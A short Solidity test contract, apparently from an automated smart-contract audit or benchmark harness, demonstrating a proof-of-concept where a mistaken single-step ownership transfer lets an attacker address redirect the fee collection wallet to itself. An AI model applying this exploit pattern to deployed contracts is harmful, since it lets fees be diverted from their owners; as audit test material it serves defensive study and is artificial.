// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Legitimate owner mistakenly transfers ownership to attacker (single-step).
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "ownership not transferred");

        // Attacker, now owner, exercises onlyOwner configuration power.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not hijacked");
    }
}
